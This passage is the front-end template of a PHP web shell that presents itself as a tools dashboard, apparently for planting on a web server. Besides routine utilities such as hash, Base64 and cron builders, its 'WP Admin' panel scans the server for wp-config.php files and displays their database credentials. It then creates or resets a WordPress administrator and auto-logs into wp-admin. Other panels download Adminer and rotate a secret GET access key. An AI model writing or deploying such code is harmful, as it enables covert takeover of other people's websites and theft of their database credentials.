          <tr><td><?=htmlspecialchars(ucwords(str_replace('_',' ',$k)))?></td><td><?=htmlspecialchars($v)?></td></tr>
          <?php endforeach;?>
          <tr><td>PHP Extensions</td><td><details><summary style="cursor:pointer;color:var(--v2)"><?=count(get_loaded_extensions())?> loaded</summary><div style="margin-top:7px;font-size:.72rem;line-height:1.8"><?=implode(', ',get_loaded_extensions())?></div></details></td></tr>
        </table>
      </div>
    </div>
  </div>

  <!-- TOOL: HASH GENERATOR -->
  <div id="tool-hash" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-hashtag"></i></div><span class="panel-hdr-title"><?=$t['tool_hash']?></span></div>
      <div class="tool-section-body">
        <div class="tool-row">
          <span class="tool-label"><?=$t['hash_text']?></span>
          <input type="text" id="hashInput" class="field-sm" style="flex:1" placeholder="Enter text to hash...">
          <button class="btn btn-v" onclick="doHash()"><i class="fa-solid fa-hashtag"></i> <?=$t['generate']?></button>
        </div>
        <div id="hashResult" style="display:none;display:flex;flex-direction:column;gap:7px">
          <?php foreach(['md5'=>'MD5','sha1'=>'SHA1','sha256'=>'SHA256','sha512'=>'SHA512'] as $hk=>$hl):?>
          <div>
            <div style="font-size:.65rem;color:var(--dim);margin-bottom:3px;display:flex;align-items:center;gap:6px"><?=$hl?> <button class="copy-btn" onclick="copyText('hash-<?=$hk?>')">copy</button></div>
            <div class="tool-result" id="hash-<?=$hk?>">—</div>
          </div>
          <?php endforeach;?>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: BASE64 -->
  <div id="tool-base64" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-code"></i></div><span class="panel-hdr-title"><?=$t['tool_base64']?></span></div>
      <div class="tool-section-body">
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px"><?=$t['input']?></div>
          <textarea id="b64Input" class="field" style="height:100px"placeholder="Enter text or Base64..."></textarea>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap">
          <button class="btn btn-v" onclick="doB64('enc')"><i class="fa-solid fa-lock"></i> <?=$t['encode']?></button>
          <button class="btn btn-c" onclick="doB64('dec')"><i class="fa-solid fa-unlock"></i> <?=$t['decode']?></button>
          <button class="btn btn-ghost" onclick="copyText('b64Output')">Copy <?=$t['output']?></button>
          <button class="btn btn-ghost" style="margin-left:auto" onclick="document.getElementById('b64Input').value='';document.getElementById('b64Output').textContent='—'">Clear</button>
        </div>
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px;display:flex;align-items:center;gap:7px"><?=$t['output']?> <button class="copy-btn" onclick="copyText('b64Output')">copy</button></div>
          <div class="tool-result" id="b64Output">—</div>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: CHMOD CALC -->
  <div id="tool-chmod" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-lock"></i></div><span class="panel-hdr-title"><?=$t['tool_chmod']?></span></div>
      <div class="tool-section-body">
        <div class="chmod-grid">
          <?php foreach(['Owner','Group','Other'] as $grp):$pfx=strtolower(substr($grp,0,1));?>
          <div class="chmod-group">
            <div class="chmod-group-title"><?=$grp?></div>
            <div class="chmod-cb-row">
              <label class="chmod-cb-item"><input type="checkbox" class="chmod-cb" data-val="4" data-grp="<?=$pfx?>" onchange="calcChmod()"> Read (r)</label>
              <label class="chmod-cb-item"><input type="checkbox" class="chmod-cb" data-val="2" data-grp="<?=$pfx?>" onchange="calcChmod()"> Write (w)</label>
              <label class="chmod-cb-item"><input type="checkbox" class="chmod-cb" data-val="1" data-grp="<?=$pfx?>" onchange="calcChmod()"> Execute (x)</label>
            </div>
          </div>
          <?php endforeach;?>
        </div>
        <div class="chmod-result-big" id="chmodResult">000</div>
        <div style="display:flex;gap:7px;flex-wrap:wrap">
          <?php foreach(['755'=>'755 (rwxr-xr-x)','644'=>'644 (rw-r--r--)','777'=>'777 (rwxrwxrwx)','600'=>'600 (rw-------)','444'=>'444 (r--r--r--)'] as $v=>$l):?>
          <button class="btn btn-ghost" style="font-size:.72rem" onclick="setChmod('<?=$v?>')"><?=$l?></button>
          <?php endforeach;?>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: JSON FORMATTER -->
  <div id="tool-json" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-brackets-curly"></i></div><span class="panel-hdr-title"><?=$t['tool_json']?></span></div>
      <div class="tool-section-body">
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px"><?=$t['input']?> (raw JSON)</div>
          <textarea id="jsonInput" class="field" style="height:120px" placeholder='{"key":"value","arr":[1,2,3]}'></textarea>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap">
          <button class="btn btn-v" onclick="doJson('format')"><i class="fa-solid fa-align-left"></i> <?=$t['format']?></button>
          <button class="btn btn-c" onclick="doJson('minify')"><i class="fa-solid fa-compress"></i> Minify</button>
          <button class="btn btn-ghost" onclick="copyText('jsonOutput')">Copy</button>
        </div>
        <div>
          <div id="jsonStatus" style="font-size:.72rem;margin-bottom:5px"></div>
          <div class="tool-result" id="jsonOutput">—</div>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: REGEX TESTER -->
  <div id="tool-regex" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-magnifying-glass-plus"></i></div><span class="panel-hdr-title"><?=$t['tool_regex']?></span></div>
      <div class="tool-section-body">
        <div class="tool-row">
          <span class="tool-label"><?=$t['pattern']?></span>
          <input type="text" id="regexPattern" class="field-sm" style="flex:1" placeholder="/pattern/i">
        </div>
        <div class="tool-row">
          <span class="tool-label"><?=$t['subject']?></span>
          <input type="text" id="regexSubject" class="field-sm" style="flex:1" placeholder="Test string here...">
        </div>
        <button class="btn btn-v" onclick="doRegex()"><i class="fa-solid fa-play"></i> <?=$t['test']?></button>
        <div id="regexResult" class="tool-result">—</div>
      </div>
    </div>
  </div>

  <!-- TOOL: HTPASSWD -->
  <div id="tool-htpasswd" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-key"></i></div><span class="panel-hdr-title"><?=$t['tool_htpasswd']?></span></div>
      <div class="tool-section-body">
        <div class="tool-row">
          <span class="tool-label">Username</span>
          <input type="text" id="htUser" class="field-sm" style="flex:1" placeholder="admin">
        </div>
        <div class="tool-row">
          <span class="tool-label">Password</span>
          <input type="password" id="htPass" class="field-sm" style="flex:1" placeholder="••••••••">
          <button class="btn btn-ghost" onclick="toggleHtPass()"><i class="fa-solid fa-eye" id="htEyeIcon"></i></button>
        </div>
        <button class="btn btn-v" onclick="doHtpasswd()"><i class="fa-solid fa-key"></i> <?=$t['generate']?></button>
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px;display:flex;align-items:center;gap:7px">
            <?=$t['result']?> <button class="copy-btn" onclick="copyText('htResult')">copy</button>
          </div>
          <div class="tool-result" id="htResult">—</div>
        </div>
        <div style="font-size:.7rem;color:var(--mute)"><i class="fa-solid fa-circle-info" style="color:var(--v2)"></i>
          <?=$lang==='id'?'Hasil dapat langsung di-paste ke file .htpasswd':'Result can be pasted directly into your .htpasswd file'?>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: IMAGE CONVERTER -->
  <div id="tool-imgconv" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-image"></i></div><span class="panel-hdr-title"><?=$t['tool_imgcomp']?></span></div>
      <div class="tool-section-body">
        <?php if(!function_exists('imagecreatefromstring')):?>
        <div style="color:var(--r);font-size:.78rem"><i class="fa-solid fa-triangle-exclamation"></i> GD extension not available on this server.</div>
        <?php else:?>
        <form id="imgConvForm" onsubmit="doImgConv(event)">
          <div style="display:flex;flex-direction:column;gap:10px">
            <div class="tool-row">
              <span class="tool-label"><?=$t['select_image']?></span>
              <input type="file" id="imgFile" class="field-sm" accept="image/*" style="flex:1">
            </div>
            <div class="tool-row">
              <span class="tool-label"><?=$lang==='id'?'Format output':'Output format'?></span>
              <select id="imgFmt" class="field-sm" style="flex:none;width:120px">
                <option value="png">PNG</option>
                <option value="jpg">JPEG</option>
                <option value="webp">WebP</option>
                <option value="gif">GIF</option>
              </select>
              <span class="tool-label" style="min-width:60px"><?=$t['img_quality']?></span>
              <input type="number" id="imgQuality" class="field-sm" style="flex:none;width:70px" value="85" min="1" max="100">
            </div>
            <div class="tool-row">
              <span class="tool-label"><?=$t['resize_width']?></span>
              <input type="number" id="imgW" class="field-sm" style="flex:1" placeholder="0 = auto">
              <span class="tool-label" style="min-width:60px"><?=$t['resize_height']?></span>
              <input type="number" id="imgH" class="field-sm" style="flex:1" placeholder="0 = auto">
            </div>
            <button type="submit" class="btn btn-v"><i class="fa-solid fa-image"></i> <?=$t['convert']?></button>
          </div>
        </form>
        <div id="imgConvResult" style="display:none">
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:7px" id="imgConvInfo"></div>
          <img id="imgConvPreview" style="max-width:100%;border:1px solid var(--b2);border-radius:var(--rads)">
          <div style="margin-top:8px"><a id="imgConvDownload" class="btn btn-c" download><i class="fa-solid fa-download"></i> Download</a></div>
        </div>
        <?php endif;?>
      </div>
    </div>
  </div>

  <!-- TOOL: PHP INFO -->
  <div id="tool-phpinfo" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-brands fa-php"></i></div><span class="panel-hdr-title"><?=$t['tool_phpinfo']?></span></div>
      <div class="tool-section-body">
        <div style="font-size:.78rem;color:var(--dim)"><?=$lang==='id'?'PHP Info akan ditampilkan di tab/jendela baru.':'PHP Info will open in a new tab/window.'?></div>
        <a href="?dir=<?=$eDir?>&phpinfo=1<?=$lp?>" target="_blank" class="btn btn-v"><i class="fa-brands fa-php"></i> <?=$t['open_tool']?> phpinfo()</a>
      </div>
    </div>
  </div>

  <!-- TOOL: CRON BUILDER -->
  <div id="tool-cron" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-clock-rotate-left"></i></div><span class="panel-hdr-title"><?=$t['tool_cron']?></span></div>
      <div class="tool-section-body">
        <div style="display:grid;grid-template-columns:repeat(5,1fr);gap:8px">
          <?php
          $cronFields=[
              'minute'     =>['label'=>'Minute','ph'=>'0-59 or *','tip'=>'0=top of hour, */5=every 5min'],
              'hour'       =>['label'=>'Hour','ph'=>'0-23 or *','tip'=>'0=midnight, 12=noon'],
              'day_month'  =>['label'=>'Day (Month)','ph'=>'1-31 or *','tip'=>'Day of month'],
              'month'      =>['label'=>'Month','ph'=>'1-12 or *','tip'=>'1=Jan, 12=Dec'],
              'day_week'   =>['label'=>'Day (Week)','ph'=>'0-6 or *','tip'=>'0=Sun, 6=Sat'],
          ];
          foreach($cronFields as $fk=>$fv):?>
          <div>
            <div style="font-size:.65rem;color:var(--dim);margin-bottom:4px;font-weight:700"><?=$fv['label']?></div>
            <input type="text" id="cron-<?=$fk?>" class="field-sm" placeholder="<?=$fv['ph']?>" oninput="buildCron()" title="<?=$fv['tip']?>" value="*">
          </div>
          <?php endforeach;?>
        </div>
        <div style="display:flex;gap:8px;align-items:center;flex-wrap:wrap">
          <div class="tool-result" id="cronOutput" style="flex:1;min-height:auto;padding:10px 14px;font-size:.9rem">* * * * *</div>
          <button class="copy-btn" onclick="copyText('cronOutput')" style="padding:6px 12px">Copy</button>
        </div>
        <div style="font-size:.72rem;color:var(--dim)">
          <strong style="color:var(--v3)"><?=$lang==='id'?'Preset:':'Presets:'?></strong>
        </div>
        <div style="display:flex;gap:6px;flex-wrap:wrap">
          <?php
          $presets=[
              '* * * * *'     =>$lang==='id'?'Setiap menit':'Every minute',
              '0 * * * *'     =>$lang==='id'?'Setiap jam':'Every hour',
              '0 0 * * *'     =>$lang==='id'?'Setiap hari tengah malam':'Daily midnight',
              '0 0 * * 0'     =>$lang==='id'?'Setiap Minggu':'Every Sunday',
              '0 0 1 * *'     =>$lang==='id'?'Setiap awal bulan':'Monthly',
              '*/5 * * * *'   =>$lang==='id'?'Setiap 5 menit':'Every 5 min',
              '0 9-17 * * 1-5'=>$lang==='id'?'Jam kerja':'Business hours',
          ];
          foreach($presets as $pv=>$pl):?>
          <button class="btn btn-ghost" style="font-size:.7rem;padding:4px 10px" onclick="setCron('<?=$pv?>')"><?=$pl?></button>
          <?php endforeach;?>
        </div>
        <div id="cronDesc" style="font-size:.76rem;color:var(--c2);background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);padding:9px 13px;"></div>
      </div>
    </div>
  </div>

  <!-- TOOL: UUID GENERATOR -->
  <div id="tool-uuid" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-fingerprint"></i></div><span class="panel-hdr-title"><?=$t['tool_uuid']?></span></div>
      <div class="tool-section-body">
        <div class="tool-row">
          <span class="tool-label"><?=$lang==='id'?'Jumlah UUID':'Number of UUIDs'?></span>
          <input type="number" id="uuidCount" class="field-sm" value="1" min="1" max="20" style="flex:none;width:80px">
          <button class="btn btn-v" onclick="doUUID()"><i class="fa-solid fa-fingerprint"></i> <?=$t['generate']?></button>
        </div>
        <div id="uuidResult" class="tool-result">—</div>
        <button class="copy-btn" onclick="copyText('uuidResult')" style="margin-top:8px"><?=$t['copy_to_clipboard']?></button>
      </div>
    </div>
  </div>

  <!-- TOOL: URL ENCODER/DECODER -->
  <div id="tool-urlenc" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-link"></i></div><span class="panel-hdr-title"><?=$t['tool_urlenc']?></span></div>
      <div class="tool-section-body">
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px"><?=$t['input']?></div>
          <textarea id="urlencInput" class="field" style="height:100px" placeholder="Enter text or URL..."></textarea>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap">
          <button class="btn btn-v" onclick="doUrlEnc('encode')"><i class="fa-solid fa-lock"></i> <?=$t['encode']?></button>
          <button class="btn btn-c" onclick="doUrlEnc('decode')"><i class="fa-solid fa-unlock"></i> <?=$t['decode']?></button>
          <button class="btn btn-ghost" onclick="copyText('urlencResult')">Copy</button>
        </div>
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px;display:flex;align-items:center;gap:7px"><?=$t['output']?> <button class="copy-btn" onclick="copyText('urlencResult')">copy</button></div>
          <div class="tool-result" id="urlencResult">—</div>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: TEXT STATISTICS -->
  <div id="tool-textstats" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-rectangle-list"></i></div><span class="panel-hdr-title"><?=$t['tool_textstats']?></span></div>
      <div class="tool-section-body">
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin-bottom:5px"><?=$t['input']?></div>
          <textarea id="statsInput" class="field" style="height:120px" placeholder="Enter text to analyze..." oninput="doTextStats()"></textarea>
        </div>
        <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(120px,1fr));gap:10px;margin-top:10px">
          <div>
            <div style="font-size:.7rem;color:var(--dim);margin-bottom:3px"><?=$lang==='id'?'Karakter':'Characters'?></div>
            <div class="tool-result" id="stat-chars" style="min-height:auto;padding:8px;font-size:1rem;font-weight:600">0</div>
          </div>
          <div>
            <div style="font-size:.7rem;color:var(--dim);margin-bottom:3px"><?=$lang==='id'?'Karakter (no space)':'Chars (no space)'?></div>
            <div class="tool-result" id="stat-charsnospace" style="min-height:auto;padding:8px;font-size:1rem;font-weight:600">0</div>
          </div>
          <div>
            <div style="font-size:.7rem;color:var(--dim);margin-bottom:3px"><?=$lang==='id'?'Kata':'Words'?></div>
            <div class="tool-result" id="stat-words" style="min-height:auto;padding:8px;font-size:1rem;font-weight:600">0</div>
          </div>
          <div>
            <div style="font-size:.7rem;color:var(--dim);margin-bottom:3px"><?=$lang==='id'?'Baris':'Lines'?></div>
            <div class="tool-result" id="stat-lines" style="min-height:auto;padding:8px;font-size:1rem;font-weight:600">0</div>
          </div>
          <div>
            <div style="font-size:.7rem;color:var(--dim);margin-bottom:3px"><?=$lang==='id'?'Kalimat':'Sentences'?></div>
            <div class="tool-result" id="stat-sentences" style="min-height:auto;padding:8px;font-size:1rem;font-weight:600">0</div>
          </div>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: PASSWORD GENERATOR -->
  <div id="tool-passgen" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-shield-halved"></i></div><span class="panel-hdr-title"><?=$t['tool_passgen']?></span></div>
      <div class="tool-section-body">
        <div class="tool-row">
          <span class="tool-label"><?=$lang==='id'?'Panjang':'Length'?></span>
          <input type="number" id="passLen" class="field-sm" value="16" min="8" max="64" style="flex:none;width:80px">
          <label style="display:flex;align-items:center;gap:5px;flex:1;margin-left:10px">
            <input type="checkbox" id="passSpecial" checked>
            <span style="font-size:.72rem"><?=$lang==='id'?'Karakter spesial':'Special chars'?></span>
          </label>
        </div>
        <button class="btn btn-v" onclick="doPassGen()" style="width:100%"><i class="fa-solid fa-shuffle"></i> <?=$t['generate']?></button>
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin:10px 0 5px 0;display:flex;align-items:center;gap:7px"><?=$t['result']?> <button class="copy-btn" onclick="copyText('passResult')">copy</button></div>
          <div class="tool-result" id="passResult">—</div>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: TIMESTAMP CONVERTER -->
  <div id="tool-timestamp" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-calendar-days"></i></div><span class="panel-hdr-title"><?=$t['tool_timestamp']?></span></div>
      <div class="tool-section-body">
        <div style="display:flex;gap:10px;margin-bottom:10px">
          <label style="display:flex;align-items:center;gap:5px;flex:1">
            <input type="radio" name="tsOp" value="todate" onchange="updateTsOp()" checked>
            <span style="font-size:.72rem"><?=$lang==='id'?'Timestamp → Tanggal':'Timestamp → Date'?></span>
          </label>
          <label style="display:flex;align-items:center;gap:5px;flex:1">
            <input type="radio" name="tsOp" value="totimestamp" onchange="updateTsOp()">
            <span style="font-size:.72rem"><?=$lang==='id'?'Tanggal → Timestamp':'Date → Timestamp'?></span>
          </label>
        </div>
        <div class="tool-row">
          <input type="text" id="tsInput" class="field" placeholder="2025-04-22 15:30:00 or 1734891600" style="width:100%">
        </div>
        <button class="btn btn-v" onclick="doTimestamp()" style="width:100%"><i class="fa-solid fa-arrow-right-arrow-left"></i> <?=$lang==='id'?'Konversi':'Convert'?></button>
        <div>
          <div style="font-size:.72rem;color:var(--dim);margin:10px 0 5px 0;display:flex;align-items:center;gap:7px"><?=$t['result']?> <button class="copy-btn" onclick="copyText('tsResult')">copy</button></div>
          <div class="tool-result" id="tsResult">—</div>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: WP ADMIN -->
  <?php
  $wpScan  = $_SESSION['apc_wp_scan']  ?? null; unset($_SESSION['apc_wp_scan']);
  $wpFlash = $_SESSION['apc_wp_flash'] ?? null; unset($_SESSION['apc_wp_flash']);
  $apcNewKey = $_SESSION['apc_newkey'] ?? null; unset($_SESSION['apc_newkey']);
  $wpOpen  = ($wpScan || $wpFlash) ? ' active' : '';
  $wpHintBase  = $wpScan['base'] ?? (string)($_SERVER['DOCUMENT_ROOT'] ?? $current_dir);
  $wpDefPass   = 'Ap3' . mt_rand(10000, 99999) . '!g';
  $wpFlashSite = '';
  if (is_array($wpFlash)) {
      $wpFlashSite = !empty($wpFlash['siteurl'])
          ? rtrim((string)$wpFlash['siteurl'], '/')
          : 'http://' . (string)($_SERVER['HTTP_HOST'] ?? 'localhost');
  }
  $apcAdminerPath = $current_dir . DIRECTORY_SEPARATOR . 'adminer.php';
  $apcAdminerHere = is_file($apcAdminerPath);
  ?>
  <div id="tool-wpadmin" class="tool-panel<?=$wpOpen?>">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-brands fa-wordpress"></i></div><span class="panel-hdr-title"><?=$t['tool_wpadmin']?></span></div>
      <div class="tool-section-body">
        <?php if(is_array($wpFlash)): ?>
          <?php if(!empty($wpFlash['ok'])): ?>
          <div style="background:rgba(120,200,140,.1);border:1px solid rgba(120,200,140,.35);border-radius:var(--rads);padding:12px 14px;display:flex;flex-direction:column;gap:9px">
            <div style="color:#7fd6a0;font-weight:700;font-size:.8rem"><i class="fa-solid fa-circle-check"></i>
              <?=!empty($wpFlash['created']) ? 'Administrator baru dibuat' : 'Password administrator direset'?> — user ID <?=$wpFlash['uid']?>
            </div>
            <div style="font-family:'Fira Code',monospace;font-size:.76rem;color:var(--c2)">
              user: <strong><?=htmlspecialchars((string)$wpFlash['login'])?></strong> &nbsp;·&nbsp; pass: <strong><?=htmlspecialchars((string)$wpFlash['pass'])?></strong>
            </div>
            <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center">
              <form method="post" action="<?=htmlspecialchars($wpFlashSite)?>/wp-login.php" target="_blank" style="margin:0">
                <input type="hidden" name="log" value="<?=htmlspecialchars((string)$wpFlash['login'])?>">
                <input type="hidden" name="pwd" value="<?=htmlspecialchars((string)$wpFlash['pass'])?>">
                <input type="hidden" name="wp-submit" value="Log In">
                <input type="hidden" name="redirect_to" value="<?=htmlspecialchars($wpFlashSite)?>/wp-admin/">
                <input type="hidden" name="testcookie" value="1">
                <button type="submit" class="btn btn-v"><i class="fa-solid fa-right-to-bracket"></i> Auto-login wp-admin</button>
              </form>
              <a class="btn btn-ghost" href="<?=htmlspecialchars($wpFlashSite)?>/wp-admin/" target="_blank"><i class="fa-solid fa-gauge-high"></i> wp-admin</a>
              <span style="font-size:.68rem;color:var(--mute);font-family:'Fira Code',monospace"><?=htmlspecialchars($wpFlashSite)?></span>
            </div>
          </div>
          <?php else: ?>
          <div style="background:rgba(255,43,58,.1);border:1px solid rgba(255,43,58,.35);border-radius:var(--rads);padding:12px 14px;font-size:.78rem;color:#ff9a9a;word-break:break-word">
            <i class="fa-solid fa-circle-xmark"></i> <?=htmlspecialchars((string)($wpFlash['msg'] ?? 'gagal'))?>
          </div>
          <?php endif; ?>
        <?php endif; ?>

        <form method="post" action="?dir=<?=$eDir?>&tab=tools<?=$lp?>">
          <div class="tool-row">
            <span class="tool-label"><?=$lang==='id'?'Base path':'Base path'?></span>
            <input type="text" name="wp_base" class="field-sm" style="flex:1" value="<?=htmlspecialchars((string)$wpHintBase)?>" placeholder="<?=htmlspecialchars((string)($_SERVER['DOCUMENT_ROOT'] ?? '/home'))?>">
            <button type="submit" name="wp_scan" value="1" class="btn btn-v"><i class="fa-solid fa-magnifying-glass"></i> Scan</button>
          </div>
        </form>
        <div style="font-size:.7rem;color:var(--mute)">
          <i class="fa-solid fa-circle-info" style="color:var(--v2)"></i>
          <?=$lang==='id'?'Scan rekursif (max depth 6) untuk wp-config.php, lalu buat / reset administrator via PDO MySQL.':'Recursive scan (max depth 6) for wp-config.php, then create / reset an administrator over PDO MySQL.'?>
        </div>

        <?php if(is_array($wpScan)): ?>
          <div style="font-size:.76rem;color:var(--dim)">
            <strong style="color:var(--c2)"><?=count($wpScan['found'])?></strong> wp-config.php —
            <code style="color:var(--c2)"><?=htmlspecialchars((string)$wpScan['base'])?></code>
          </div>
          <?php if(empty($wpScan['found'])): ?>
          <div style="font-size:.78rem;color:var(--mute);padding:10px 0">
            <i class="fa-solid fa-circle-xmark" style="color:var(--r)"></i>
            <?=$lang==='id'?'Tidak ada wp-config.php. Coba base path lain (mis. /home, /var/www, C:/laragon/www).':'No wp-config.php. Try another base path (e.g. /home, /var/www).'?>
          </div>
          <?php else: ?>
            <?php foreach(array_slice($wpScan['found'], 0, 25) as $cf): $ci = apc_wp_parse_config($cf); ?>
            <div style="background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);padding:12px 14px;display:flex;flex-direction:column;gap:9px">
              <div style="font-family:'Fira Code',monospace;font-size:.72rem;color:var(--c2);word-break:break-all"><i class="fa-brands fa-wordpress" style="color:#6ab0f3"></i> <?=htmlspecialchars((string)$cf)?></div>
              <?php if(is_array($ci)): ?>
              <div style="font-size:.72rem;color:var(--dim);display:flex;gap:14px;flex-wrap:wrap">
                <span>DB: <strong style="color:var(--txt)"><?=htmlspecialchars((string)$ci['name'])?></strong></span>
                <span>User: <strong style="color:var(--txt)"><?=htmlspecialchars((string)$ci['user'])?></strong></span>
                <span>Host: <strong style="color:var(--txt)"><?=htmlspecialchars((string)$ci['host'])?></strong></span>
                <span>Prefix: <strong style="color:var(--txt)"><?=htmlspecialchars((string)$ci['prefix'])?></strong></span>
              </div>
              <form method="post" action="?dir=<?=$eDir?>&tab=tools<?=$lp?>" style="display:flex;gap:8px;flex-wrap:wrap;align-items:center">
                <input type="hidden" name="wp_conf" value="<?=htmlspecialchars((string)$cf)?>">
                <input type="text" name="wp_login" class="field-sm" style="flex:1;min-width:110px" value="admin" placeholder="username">
                <input type="text" name="wp_pass" class="field-sm" style="flex:1;min-width:130px" value="<?=htmlspecialchars($wpDefPass)?>" placeholder="password">
                <input type="text" name="wp_email" class="field-sm" style="flex:1;min-width:140px" value="" placeholder="email (opsional)">
                <button type="submit" name="wp_make_admin" value="1" class="btn btn-v"><i class="fa-brands fa-wordpress"></i> <?=$lang==='id'?'Buat / Reset Admin':'Create / Reset Admin'?></button>
              </form>
              <?php else: ?>
              <div style="font-size:.74rem;color:#ff9a9a">wp-config.php tidak bisa dibaca (permission).</div>
              <?php endif; ?>
            </div>
            <?php endforeach; ?>
            <?php if(count($wpScan['found']) > 25): ?>
            <div style="font-size:.72rem;color:var(--mute)">… <?=count($wpScan['found']) - 25?> <?=$lang==='id'?'lainnya tidak ditampilkan':'more not shown'?></div>
            <?php endif; ?>
          <?php endif; ?>
        <?php endif; ?>
      </div>
    </div>
  </div>

  <!-- TOOL: ADMINER -->
  <div id="tool-adminer" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-table-columns"></i></div><span class="panel-hdr-title"><?=$t['tool_adminer']?></span></div>
      <div class="tool-section-body">
        <div style="font-size:.78rem;color:var(--dim)">
          <?=$lang==='id'
            ? 'Dashboard ini mengunduh <code style="color:var(--c2)">adminer.php</code> (single file) ke folder aktif lalu membukanya. File dilindungi guard session — hanya bisa dibuka kalau sudah login di dashboard ini.'
            : 'This dashboard downloads <code style="color:var(--c2)">adminer.php</code> (single file) into the current folder and opens it. The file is session-guarded — only reachable when logged in here.'?>
        </div>
        <div class="editor-meta">
          <span><i class="fa-solid fa-folder"></i> <?=htmlspecialchars($current_dir)?></span>
          <span><i class="fa-solid fa-database"></i> <?=$apcAdminerHere ? '<strong style="color:var(--g)">adminer.php ADA</strong>' : 'adminer.php belum ada'?></span>
          <span><i class="fa-brands fa-php"></i> curl: <?=apc_func_ok('curl_exec') ? 'ok' : 'n/a'?></span>
          <span><i class="fa-solid fa-file-arrow-down"></i> allow_url_fopen: <?=@ini_get('allow_url_fopen') ? 'on' : 'off'?></span>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap">
          <a class="btn btn-v" href="?dir=<?=$eDir?>&tab=tools&adminer=1<?=$lp?>"><i class="fa-solid fa-database"></i> <?=$apcAdminerHere ? ($lang==='id'?'Buka Adminer':'Open Adminer') : ($lang==='id'?'Download & Buka Adminer':'Download & Open Adminer')?></a>
          <?php if($apcAdminerHere): ?>
          <a class="btn btn-r" href="?dir=<?=$eDir?>&tab=tools&adminer_del=1<?=$lp?>"><i class="fa-solid fa-trash"></i> <?=$lang==='id'?'Hapus adminer.php':'Delete adminer.php'?></a>
          <?php endif; ?>
        </div>
      </div>
    </div>
  </div>

  <!-- TOOL: SETTINGS AKSES -->
  <div id="tool-settings" class="tool-panel<?=$apcNewKey ? ' active' : ''?>">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-sliders"></i></div><span class="panel-hdr-title"><?=$t['tool_settings']?></span></div>
      <div class="tool-section-body">
        <?php if($apcNewKey): ?>
        <div style="background:rgba(120,200,140,.1);border:1px solid rgba(120,200,140,.35);border-radius:var(--rads);padding:12px 14px;font-size:.8rem;color:#7fd6a0">
          <i class="fa-solid fa-circle-check"></i> <?=$lang==='id'?'Kunci baru aktif.':'New key active.'?>
          <div style="font-family:'Fira Code',monospace;color:var(--c2);margin-top:6px;word-break:break-all">index.php?<?=htmlspecialchars((string)$apcNewKey)?></div>
        </div>
        <?php endif; ?>
        <div class="editor-meta">
          <span><i class="fa-solid fa-key"></i> mode: GET key + md5</span>
          <span><i class="fa-solid fa-fingerprint"></i> hash: <code><?=htmlspecialchars((string)$valid_hash)?></code></span>
          <span><i class="fa-solid fa-file-shield"></i> index.php writable: <?=is_writable(APC_BASE_FILE) ? '<strong style="color:var(--g)">ya</strong>' : '<strong style="color:var(--r)">tidak</strong>'?></span>
        </div>
        <form method="post" action="?dir=<?=$eDir?>&tab=tools<?=$lp?>">
          <div class="tool-row">
            <span class="tool-label"><?=$lang==='id'?'Kunci baru':'New key'?></span>
            <input type="text" name="access_key" class="field-sm" style="flex:1" placeholder="<?=$lang==='id'?'mis. rahasia2026':'e.g. mysecret2026'?>" autocomplete="off">
